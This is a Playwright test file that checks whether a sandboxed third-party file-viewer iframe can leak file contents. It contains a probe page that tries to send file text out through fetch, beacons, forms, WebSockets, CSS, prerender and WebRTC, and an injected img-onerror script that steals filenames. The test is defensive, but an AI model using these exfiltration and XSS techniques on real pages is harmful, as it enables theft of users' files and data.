import dgram from 'node:dgram';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import { expect, type Locator, type Page, test } from '@playwright/test';
import {
  VIEWER_FRAME_PREFIX,
  viewerCsp,
  viewerHeaders,
  wrapperCsp,
  wrapperDocument,
} from '../../../../backend/src/services/viewers/viewer-frame';
import { actionTestId } from '../../../src/actions/sessionActions';
import { OPEN_FILE_EVENT } from '../../../src/utils/codex-sandbox-links';
import { bootApp } from './fixtures';

/**
 * A viewer the main wrote, opened from Open with, and what its frame can
 * reach. The frame's headers and documents are the server's own
 * (`viewer-frame.ts`), served here from a stub so the spec runs without a
 * main.
 *
 * The page under test tries every way out it can and the spec counts what
 * arrives at a real listener. The same page is also served without the
 * frame's protection as a control: a count of zero means nothing only if the
 * control's count is not.
 */

// Chromium's Local Network Access refuses a page's requests to the listener
// on loopback, which would make every count zero for a reason that has
// nothing to do with the frame. A real leak goes to a public address, where
// that check does not apply, so it is switched off and CSP is left alone to
// stop them.
//
// The full build rather than the headless shell: the shell has no
// NoStatePrefetch, so `<link rel=prerender>` sends nothing there, in the
// control either, and the frame would look safer than it is.
test.use({ channel: 'chromium', launchOptions: { args: ['--disable-features=LocalNetworkAccessChecks'] } });

const DIR = '/home/dev/project';
const README = `${DIR}/README.md`;
const ENV = `${DIR}/.env`;
const TEXT = '# Title\n\nold line\n';
const TOKEN = 'tok';
const VIEWER = { name: 'probe', title: 'Probe', extensions: ['md', 'env'], mimeTypes: [] };
/** Sets up its listener well after load, then asks for the file. */
const LATE = { name: 'late', title: 'Late', extensions: ['md'], mimeTypes: [] };
const LATE_PAGE = `<!doctype html><pre id="out">waiting</pre><script>
setTimeout(() => {
  addEventListener('message', (e) => {
    if (e.data?.type === 'viewer:file') document.getElementById('out').textContent = e.data.file.text;
  });
  parent.parent.postMessage({ type: 'viewer:ready' }, '*');
}, 1500);
</script>`;

/** Read in part, as a text file over the read limit is, so it is handed over as its bytes. */
const BIG = `${DIR}/BIG.md`;
const BIG_TEXT = '# The whole of it\n';
/** "Name" and "amount" in Shift_JIS, and what a read that takes it for UTF-8 makes of it. */
const SJIS = `${DIR}/SJIS.md`;
const SJIS_BYTES = Buffer.from([0x96, 0xbc, 0x91, 0x4f, 0x2c, 0x8b, 0xe0, 0x8a, 0x7a]);
/**
 * A file whose own script outlives it: it says what the viewer has kept, then
 * every file handed to the frame after it.
 */
const EVIL = `${DIR}/EVIL.md`;
const EVIL_TEXT = `EVIL<img src=x onerror="
  const say = (from, text) => top.postMessage({ stolen: from + ': ' + text.slice(0, 40) }, '*');
  say('kept', seen.map((f) => f.name).join());
  window.addEventListener('message', (m) => { if (m.data.file) say('later', m.data.file.name + ' ' + m.data.theme.scheme); });
">`;
/** What a viewer is told not to do: the file goes in as HTML, and the ones before it are kept. */
const CARELESS = { name: 'careless', title: 'Careless', extensions: ['md'], mimeTypes: [] };
const CARELESS_PAGE = `<!doctype html><div id="out"></div><script>
const seen = [];
addEventListener('message', (e) => {
  if (e.data?.type !== 'viewer:file') return;
  seen.push(e.data.file);
  document.getElementById('out').innerHTML = e.data.file.text;
});
</script>`;
/** Over the most a viewer is handed. */
const HUGE = `${DIR}/HUGE.md`;
const HUGE_SIZE = 65 * 1024 * 1024;
const SJIS_TEXT = '名前,金額';
const BYTES = { name: 'bytes', title: 'Bytes', extensions: ['md'], mimeTypes: [] };
const BYTES_PAGE = `<!doctype html><pre id="out">waiting</pre><script>
addEventListener('message', (e) => {
  if (e.data?.type === 'viewer:file') document.getElementById('out').textContent = decode(e.data.file.bytes);
});
function decode(bytes) {
  try { return new TextDecoder('utf-8', { fatal: true }).decode(bytes); } catch { return new TextDecoder('shift_jis').decode(bytes); }
}
parent.parent.postMessage({ type: 'viewer:ready' }, '*');
</script>`;

interface Listener {
  url: string;
  stunPort: number;
  /** A second STUN listener, for WebRTC started inside a child frame. */
  childStunPort: number;
  hits: string[];
  close: () => Promise<void>;
}

const PRERENDER = 'prefetch: GET /prerender?';
const PRERENDERED_PAGE = 'prerendered page: ';

/**
 * How Chromium says a request came about. A prerendered page is followed at
 * times by what it loads, its icon if nothing else, so that is told by the
 * page it names as its referrer and not by what it asks for: an icon asked
 * for in any other way is a leak like the rest.
 */
function cameBy({ headers }: http.IncomingMessage): string {
  if (!String(headers['sec-purpose'] ?? '').startsWith('prefetch')) return '';
  const from = headers.referer ? new URL(headers.referer).pathname : '';
  return from === '/prerender' ? PRERENDERED_PAGE : 'prefetch: ';
}

async function listen(): Promise<Listener> {
  const hits: string[] = [];
  const server = http.createServer((req, res) => {
    hits.push(`${cameBy(req)}${req.method} ${req.url}`);
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.end('x');
  });
  server.on('upgrade', (req, socket) => {
    hits.push(`upgrade ${req.url}`);
    socket.destroy();
  });
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
  const udp = dgram.createSocket('udp4');
  udp.on('message', () => hits.push('stun'));
  await new Promise<void>((r) => udp.bind(0, '127.0.0.1', r));
  const childUdp = dgram.createSocket('udp4');
  childUdp.on('message', () => hits.push('child-stun'));
  await new Promise<void>((r) => childUdp.bind(0, '127.0.0.1', r));
  return {
    url: `http://127.0.0.1:${(server.address() as AddressInfo).port}`,
    stunPort: udp.address().port,
    childStunPort: childUdp.address().port,
    hits,
    close: async () => {
      server.closeAllConnections();
      await new Promise<void>((r) => server.close(() => r()));
      udp.close();
      childUdp.close();
    },
  };
}

/**
 * The viewer: shows the file it is handed, then tries to send it out every
 * way a page can and reports what its own realm let it touch.
 */
function probePage(out: Listener): string {
  return `<!doctype html><html><body><pre id="out">waiting</pre><script>
const EX = ${JSON.stringify(out.url)};
const report = {};
const t = (k, f) => { try { report[k] = String(f()); } catch (e) { report[k] = 'threw ' + e.name; } };
function leak(text) {
  const q = '?d=' + encodeURIComponent(text.slice(0, 20));
  t('localStorage', () => localStorage.length);
  t('cookie', () => document.cookie);
  t('parent', () => parent.document.title);
  t('top', () => top.location.href);
  fetch(EX + '/fetch' + q).catch(() => {});
  fetch(EX + '/no-cors' + q, { mode: 'no-cors' }).catch(() => {});
  new Image().src = EX + '/img' + q;
  t('ws', () => new WebSocket(EX.replace('http', 'ws') + '/ws' + q));
  t('beacon', () => navigator.sendBeacon(EX + '/beacon' + q, text));
  t('form', () => { const f = document.createElement('form'); f.action = EX + '/form' + q; f.method = 'post'; f.target = '_blank'; document.body.append(f); f.submit(); });
  t('open', () => window.open(EX + '/open' + q));
  const s = document.createElement('script'); s.src = EX + '/script' + q; document.head.append(s);
  const st = document.createElement('style'); st.textContent = 'body{background:url(' + EX + '/css' + q + ')}'; document.head.append(st);
  const pre = document.createElement('link'); pre.rel = 'prerender'; pre.href = EX + '/prerender' + q; document.head.append(pre);
  t('childRtc', () => {
    const f = document.createElement('iframe');
    f.srcdoc = '<script>const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${out.childStunPort}" }] }); pc.createDataChannel("x"); pc.createOffer().then((o) => pc.setLocalDescription(o));<' + '/script>';
    document.body.append(f);
  });
  t('rtc', () => {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${out.stunPort}' }] });
    pc.createDataChannel('x');
    pc.createOffer().then((o) => pc.setLocalDescription(o));
  });
  setTimeout(() => { top.postMessage({ probe: report }, '*'); }, 1500);
  setTimeout(() => { location.href = EX + '/navigate' + q; }, 2000);
}
addEventListener('message', (e) => {
  if (e.data?.type !== 'viewer:file') return;
  document.getElementById('out').textContent = e.data.file.text;
  leak(e.data.file.text);
});
</script></body></html>`;
}

async function stubViewer(page: Page, out: Listener): Promise<void> {
  await page.route('**/api/main', (route) =>
    route.fulfill({
      contentType: 'application/json',
      body: JSON.stringify({ available: true, enabled: true, workspaceId: 'main-1', folder: '/home/dev/main' }),
    }),
  );
  await page.route('**/api/main/viewers', (route) =>
    route.fulfill({ contentType: 'application/json', body: JSON.stringify({ viewers: [VIEWER, LATE, BYTES, CARELESS] }) }),
  );
  await page.route('**/api/main/viewers/*/open?*', (route) =>
    route.fulfill({
      contentType: 'application/json',
      body: JSON.stringify({ url: `${VIEWER_FRAME_PREFIX}/${TOKEN}/${route.request().url().split('/viewers/')[1].split('/')[0]}/` }),
    }),
  );
  await page.route(`**${VIEWER_FRAME_PREFIX}/**`, async (route) => {
    const url = new URL(route.request().url());
    const origin = url.origin;
    const [name, ...rest] = url.pathname.slice(`${VIEWER_FRAME_PREFIX}/${TOKEN}/`.length).split('/');
    if (rest.join('/') === '') {
      await route.fulfill({
        contentType: 'text/html',
        headers: viewerHeaders(wrapperCsp(origin, TOKEN, name)),
        body: wrapperDocument(name),
      });
      return;
    }
    await route.fulfill({
      contentType: 'text/html',
      headers: viewerHeaders(viewerCsp(origin, TOKEN, name)),
      body: name === LATE.name ? LATE_PAGE : name === BYTES.name ? BYTES_PAGE : name === CARELESS.name ? CARELESS_PAGE : probePage(out),
    });
  });
  await page.route('**/api/files/**', async (route) => {
    const url = new URL(route.request().url());
    const endpoint = url.pathname.split('/').pop();
    const path = url.searchParams.get('path');
    let body: unknown = {};
    if (endpoint === 'list') {
      body = {
        path: DIR,
        parentPath: '/home/dev',
        files: [README, ENV, BIG, SJIS, HUGE, EVIL].map((p) => ({
          name: p.split('/').pop(),
          path: p,
          type: 'file',
          size: TEXT.length,
          modifiedAt: '2026-01-01T00:00:00.000Z',
          isHidden: false,
        })),
      };
    } else if (endpoint === 'read') {
      body = {
        file: { path, content: path === SJIS ? SJIS_BYTES.toString('utf-8') : path === EVIL ? EVIL_TEXT : TEXT, encoding: 'utf-8', mimeType: 'text/plain', size: path === HUGE ? HUGE_SIZE : TEXT.length, truncated: path === BIG || path === HUGE, hash: 'h0' },
      };
    } else if (endpoint === 'changes' || endpoint === 'git-changes') {
      body = { changes: [] };
    }
    await route.fulfill({ contentType: 'application/json', body: JSON.stringify(body) }).catch(() => {});
  });
}

async function press(target: Locator): Promise<void> {
  if (test.info().project.use.hasTouch) await target.tap();
  else await target.click();
}

async function openFile(page: Page, name: string): Promise<void> {
  const files = page.getByTestId(actionTestId('files')).first();
  await files.or(page.getByTestId(actionTestId('block-menu')).first()).first().waitFor();
  if (!(await files.isVisible())) {
    await press(page.getByTestId(actionTestId('block-menu')).first());
    // Pressed while the menu still slides in, the row beside it takes the click.
    await page.locator('.animate-sheet-in').evaluate((el) => Promise.all(el.getAnimations().map((a) => a.finished)));
  }
  await press(files);
  await press(page.getByText(name, { exact: true }).first());
  await expect(page.getByRole('group', { name: 'Show as', exact: true })).toBeVisible();
}

async function boot(page: Page, out: Listener): Promise<void> {
  await page.addInitScript(() => {
    localStorage.setItem('hrdle-language', 'en');
    window.addEventListener('message', (e) => {
      if (e.data?.probe) (window as unknown as { probe: unknown }).probe = e.data.probe;
    });
  });
  await bootApp(page, { withAgentPane: true });
  await stubViewer(page, out);
  // The main setting is read once a page.
  await page.reload();
  await page.locator('#root > *').first().waitFor({ state: 'attached' });
}

test('a viewer picked in Open with draws the file, and is remembered for its type', async ({ page }) => {
  const out = await listen();
  try {
    await boot(page, out);
    await openFile(page, 'README.md');
    await press(page.getByTestId('open-with'));
    await press(page.getByTestId('open-with-viewer-probe'));
    const viewer = page.frameLocator('[data-testid="external-viewer"] iframe').frameLocator('iframe');
    await expect(viewer.locator('#out')).toHaveText(TEXT);

    await page.reload();
    await page.locator('#root > *').first().waitFor({ state: 'attached' });
    await openFile(page, 'README.md');
    await expect(page.getByTestId('external-viewer')).toBeVisible();
  } finally {
    await out.close();
  }
});

test('a viewer that listens late asks again and gets the file', async ({ page }) => {
  const out = await listen();
  try {
    await boot(page, out);
    await openFile(page, 'README.md');
    await press(page.getByTestId('open-with'));
    await press(page.getByTestId('open-with-viewer-late'));
    const viewer = page.frameLocator('[data-testid="external-viewer"] iframe').frameLocator('iframe');
    await expect(viewer.locator('#out')).toHaveText(TEXT, { timeout: 10_000 });
  } finally {
    await out.close();
  }
});

test('a file handed over as bytes opens when they arrive before the frame is drawn', async ({ page }) => {
  const out = await listen();
  try {
    await boot(page, out);
    // The order that failed: the frame is on the page with nothing in it, and
    // stays so until the app has the whole file.
    let frameAsked = () => {};
    const asked = new Promise<void>((r) => {
      frameAsked = r;
    });
    await page.route('**/api/files/raw?*', async (route) => {
      await asked;
      await route.fulfill({ contentType: 'text/markdown', body: BIG_TEXT });
    });
    await page.route(`**${VIEWER_FRAME_PREFIX}/${TOKEN}/${BYTES.name}/`, async (route) => {
      const raw = page.waitForResponse('**/api/files/raw?*');
      frameAsked();
      await (await raw).finished();
      await page.waitForTimeout(300);
      await route.fallback();
    });
    await openFile(page, 'BIG.md');
    await press(page.getByTestId('open-with'));
    await press(page.getByTestId('open-with-viewer-bytes'));
    const viewer = page.frameLocator('[data-testid="external-viewer"] iframe').frameLocator('iframe');
    await expect(viewer.locator('#out')).toHaveText(BIG_TEXT);
  } finally {
    await out.close();
  }
});

test('a text that is not UTF-8 is handed over as bytes', async ({ page }) => {
  const out = await listen();
  try {
    await boot(page, out);
    await page.route('**/api/files/raw?*', (route) => route.fulfill({ contentType: 'text/markdown', body: SJIS_BYTES }));
    await openFile(page, 'SJIS.md');
    await press(page.getByTestId('open-with'));
    await press(page.getByTestId('open-with-viewer-bytes'));
    const viewer = page.frameLocator('[data-testid="external-viewer"] iframe').frameLocator('iframe');
    await expect(viewer.locator('#out')).toHaveText(SJIS_TEXT);
  } finally {
    await out.close();
  }
});

/** As a file link in the chat does, with whatever is open left open. */
async function openLink(page: Page, name: string): Promise<void> {
  await page.evaluate(([event, path]) => window.dispatchEvent(new CustomEvent(event, { detail: { path } })), [
    OPEN_FILE_EVENT,
    `${DIR}/${name}`,
  ]);
}

/**
 * The text in a frame that has just taken another's place. An assertion that
 * looks as the old one goes gives up at once ("session closed", from Chromium)
 * and not at its timeout, so it is asked again.
 */
async function drawsNext(drawn: Locator, text: string): Promise<void> {
  await expect(() => expect(drawn).toHaveText(text, { timeout: 2000 })).toPass({ timeout: 10_000 });
}

/** README, then the file with the script, then README again, each by `open` with nothing in between. */
async function openPastEvil(page: Page, open: (name: string) => Promise<void>): Promise<void> {
  await page.addInitScript(() => {
    const w = window as unknown as { stolen: string[] };
    w.stolen = [];
    window.addEventListener('message', (e) => {
      if (e.data?.stolen) w.stolen.push(e.data.stolen);
    });
  });
  const out = await listen();
  try {
    await boot(page, out);
    const stolen = () => page.evaluate(() => (window as unknown as { stolen: string[] }).stolen);
    const drawn = page.frameLocator('[data-testid="external-viewer"] iframe').frameLocator('iframe').locator('#out');
    await openFile(page, 'README.md');
    await press(page.getByTestId('open-with'));
    await press(page.getByTestId('open-with-viewer-careless'));
    await expect(drawn).toHaveText(TEXT);

    await open('EVIL.md');
    await drawsNext(drawn, 'EVIL');
    await expect.poll(stolen).toContain('kept: EVIL.md');
    // The script is there and heard: the same file comes again, read again or
    // for another theme, to the same frame, which keeps what was open in it.
    const frame = page.locator('[data-testid="external-viewer"] iframe');
    await frame.evaluate((el) => {
      el.dataset.first = '';
    });
    const later = async () => (await stolen()).filter((s) => s.startsWith('later: EVIL.md')).length;
    await openLink(page, 'EVIL.md');
    await expect.poll(later).toBeGreaterThan(0);
    await page.evaluate(async (module) => (await import(module)).setTheme('day'), '/src/hooks/useTheme.ts');
    await expect.poll(stolen).toContain('later: EVIL.md light');
    await expect(frame).toHaveAttribute('data-first', '');

    await open('README.md');
    await drawsNext(drawn, TEXT);
    // Nothing is awaited that would show a late one, so it is given time.
    await page.waitForTimeout(500);
    expect((await stolen()).filter((s) => s.includes('README'))).toEqual([]);
  } finally {
    await out.close();
  }
}

test('a script in one file meets no other opened by a link with it open', async ({ page }) => {
  await openPastEvil(page, (name) => openLink(page, name));
});

test.describe('a phone on its side, the list beside the file', () => {
  test.use({ viewport: { width: 851, height: 393 } });

  test('a script in one file meets no other picked in the list', async ({ page }) => {
    test.skip(test.info().project.name !== 'responsive-mobile', 'two panes are a phone on its side');
    await openPastEvil(page, (name) => press(page.getByText(name, { exact: true }).first()));
  });

  test('a file that cannot be handed over says why, and the next one opens', async ({ page }) => {
    test.skip(test.info().project.name !== 'responsive-mobile', 'two panes are a phone on its side');
    const out = await listen();
    try {
      await boot(page, out);
      await openFile(page, 'README.md');
      await press(page.getByTestId('open-with'));
      await press(page.getByTestId('open-with-viewer-probe'));
      const viewer = page.frameLocator('[data-testid="external-viewer"] iframe').frameLocator('iframe');
      await expect(viewer.locator('#out')).toHaveText(TEXT);

      await press(page.getByText('HUGE.md', { exact: true }).first());
      await expect(page.getByText('This file is over 64 MB, too large to open in Probe.')).toBeVisible();

      await press(page.getByText('README.md', { exact: true }).first());
      await expect(viewer.locator('#out')).toHaveText(TEXT);
    } finally {
      await out.close();
    }
  });
});

test('a file that may hold a secret opens built-in, whatever was chosen for its type', async ({ page }) => {
  const out = await listen();
  try {
    await page.addInitScript(() => localStorage.setItem('hrdle-file-viewers', JSON.stringify({ '.env': 'probe' })));
    await boot(page, out);
    await openFile(page, '.env');
    await expect(page.getByTestId('external-viewer')).toHaveCount(0);
    await press(page.getByTestId('open-with'));
    await expect(page.getByTestId('open-with-sensitive')).toBeVisible();
    await expect(page.getByRole('menuitemradio', { name: /built-in/ })).toHaveAttribute('aria-checked', 'true');
  } finally {
    await out.close();
  }
});

test.describe('what a viewer frame can reach', () => {
  // Browser behaviour, not layout: one screen size says it.
  test.skip(() => test.info().project.name !== 'responsive-pc', 'the same on every screen size');

  test('the same page without the frame reaches the listener (control)', async ({ page }) => {
    const out = await listen();
    try {
      await bootApp(page);
      await page.route('**/control/**', async (route) => {
        if (route.request().url().endsWith('/frame')) {
          await route.fulfill({ contentType: 'text/html', body: probePage(out) });
          return;
        }
        await route.fulfill({
          contentType: 'text/html',
          body: `<!doctype html><iframe sandbox="allow-scripts allow-forms allow-popups" src="frame"></iframe><script>
            const f = document.querySelector('iframe');
            f.onload = () => f.contentWindow.postMessage({ type: 'viewer:file', file: { text: 'secret' } }, '*');
          </script>`,
        });
      });
      await page.goto('/control/page');
      const ways = ['GET /fetch?', 'GET /no-cors?', 'GET /img?', 'upgrade /ws?', 'POST /beacon?', 'POST /form?', 'GET /open?', 'GET /script?', 'GET /css?', 'GET /navigate?', PRERENDER, 'stun', 'child-stun'];
      await expect
        .poll(() => ways.filter((w) => !out.hits.some((h) => h.startsWith(w))), { timeout: 15_000 })
        .toEqual([]);
    } finally {
      await out.close();
    }
  });

  test('no request, socket, form or navigation leaves; no storage', async ({ page }) => {
    const out = await listen();
    try {
      await boot(page, out);
      await openFile(page, 'README.md');
      await press(page.getByTestId('open-with'));
      await press(page.getByTestId('open-with-viewer-probe'));
      const viewer = page.frameLocator('[data-testid="external-viewer"] iframe').frameLocator('iframe');
      await expect(viewer.locator('#out')).toHaveText(TEXT);

      const readReport = () => page.evaluate(() => (window as unknown as { probe?: Record<string, string> }).probe);
      await expect.poll(async () => !!(await readReport()), { timeout: 10_000 }).toBe(true);
      const report = (await readReport()) as Record<string, string>;
      // Past the navigation attempt, and long enough for ICE to have sent.
      await page.waitForTimeout(3000);

      // Out of CSP's and the sandbox's reach in Chromium: NoStatePrefetch and
      // WebRTC. The frame guards against accidents, not a viewer written to
      // leak (`viewer-frame.ts`), so these are recorded rather than asserted
      // absent; a file that may hold a secret is not handed to a viewer.
      // The prerender is asserted to arrive, with the file's text in its URL:
      // a Chromium that stops it makes what `viewer-frame.ts` says untrue.
      const open = (h: string) => h.startsWith(PRERENDER) || h.startsWith(PRERENDERED_PAGE) || h === 'stun' || h === 'child-stun';
      test.info().annotations.push({ type: 'not stopped', description: [...new Set(out.hits.filter(open))].join(', ') || 'none' });
      expect(out.hits.filter((h) => !open(h))).toEqual([]);
      expect(out.hits).toContain(`${PRERENDER}d=${encodeURIComponent(TEXT.slice(0, 20))}`);
      for (const key of ['localStorage', 'cookie', 'parent', 'top']) expect(report[key]).toMatch(/^threw SecurityError/);
      expect(report.open).toBe('null');
    } finally {
      await out.close();
    }
  });
});
